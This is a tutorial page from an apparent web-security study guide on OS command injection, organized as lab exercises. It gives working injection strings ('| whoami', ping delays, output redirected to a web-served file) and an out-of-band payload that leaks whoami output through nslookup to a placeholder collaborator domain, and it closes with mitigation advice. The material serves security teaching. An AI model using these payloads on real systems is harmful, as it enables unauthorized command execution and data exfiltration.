[Home](../README.md) / [All topics](README.md) / Injection

# OS command injection

> **In plain words:** Input from a web page is run as a command on the server.

**On this page:** [What it is](#what-it-is) · [Basic example](#basic-example) · [Blind command injection](#blind-command-injection) · [Command separators](#command-separators) · [Mitigation](#mitigation)

## What it is

The app passes user input to the operating system without proper checks. An attacker can then run commands and may take over the application and its data.

## Basic example

1. Open a product and click **Check stock**.
2. Find the `storeId` parameter in Burp.
3. Add `| whoami` after it.
4. The reply shows the current system user.

## Blind command injection

The command runs, but its output is not shown.

### Detect it with a delay

1. Intercept the **Submit feedback** request.
2. Test each field in turn. In this lab, `email` is vulnerable.
3. Add a ping that takes about 10 seconds:

```text
email=x||ping -c 10 127.0.0.1||
```

4. A slow reply confirms the command ran.

### Save the output to a file

1. Change the `email` value:

```text
email=||whoami>/var/www/images/output.txt||
```

2. Open any product image and find its request in Burp.
3. Change the image file name to `output.txt`.
4. The reply contains the result of `whoami`.

### Use an external server (OAST)

1. Send a lookup to Burp Collaborator:

```text
email=x||nslookup x.YOUR-COLLABORATOR||
```

2. A DNS request in Collaborator confirms the command ran.
3. To see output, place a command inside the domain name:

```text
email=x||nslookup `whoami`.YOUR-COLLABORATOR||
```

## Command separators

| Works on | Separators |
|---|---|
| Windows and Unix | `&`, `&&`, `\|`, `\|\|` |
| Unix only | `;` and a new line (`0x0a` or `\n`) |

On Unix, a command can also run inside another one:

```text
`command`
$(command)
```

## Mitigation

The best fix is not to call operating system commands from application code. If you have to:

- Allow only values from a fixed list.
- Check that a number is really a number.
- Allow only letters and digits, with no spaces or symbols.

---

Previous: [NoSQL injection](10-nosql-injection.md) | Next: [XML injection and XXE](12-xml-injection-xxe.md)
